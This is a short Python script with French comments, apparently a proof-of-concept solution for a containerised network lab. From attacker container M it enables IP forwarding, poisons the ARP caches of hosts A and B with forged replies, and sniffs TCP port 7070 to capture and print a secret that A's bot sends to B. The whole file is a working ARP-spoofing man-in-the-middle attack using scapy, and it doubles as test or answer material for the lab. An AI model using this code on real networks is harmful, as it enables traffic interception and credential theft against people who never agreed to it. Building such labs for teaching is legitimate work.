#!/usr/bin/env python3
# Preuve de bout en bout, executee DANS le conteneur M (attaquant).
# Empoisonne les caches ARP de A et B, active le routage, puis capture le secret
# que le bot de A envoie a B sur le port 7070. Imprime "CAPTURED:<secret>".
import sys
import threading
import time

from scapy.all import ARP, Raw, send, sniff

IP_A = "10.9.0.5"
IP_B = "10.9.0.6"
PORT = 7070

for knob in ("/proc/sys/net/ipv4/ip_forward",
             "/proc/sys/net/ipv4/conf/all/send_redirects"):
    try:
        with open(knob, "w") as fh:
            fh.write("1" if knob.endswith("ip_forward") else "0")
    except OSError:
        pass

stop = False


def poison():
    while not stop:
        # A doit croire que B est a la MAC de M, et reciproquement.
        send(ARP(op=2, psrc=IP_B, pdst=IP_A, hwdst="ff:ff:ff:ff:ff:ff"), verbose=0)
        send(ARP(op=2, psrc=IP_A, pdst=IP_B, hwdst="ff:ff:ff:ff:ff:ff"), verbose=0)
        time.sleep(2)


threading.Thread(target=poison, daemon=True).start()
time.sleep(3)

found = {}


def grab(pkt):
    if pkt.haslayer(Raw):
        data = bytes(pkt[Raw].load)
        if b"arp-mitm-secret:" in data:
            found["flag"] = data.split(b"arp-mitm-secret:")[1].split(b"\n")[0].decode(errors="replace")


sniff(iface="eth0", filter="tcp port %d and src host %s" % (PORT, IP_A),
      prn=grab, stop_filter=lambda p: "flag" in found, timeout=50)
stop = True
time.sleep(0.2)
print("CAPTURED:" + found.get("flag", ""))
sys.exit(0 if "flag" in found else 1)
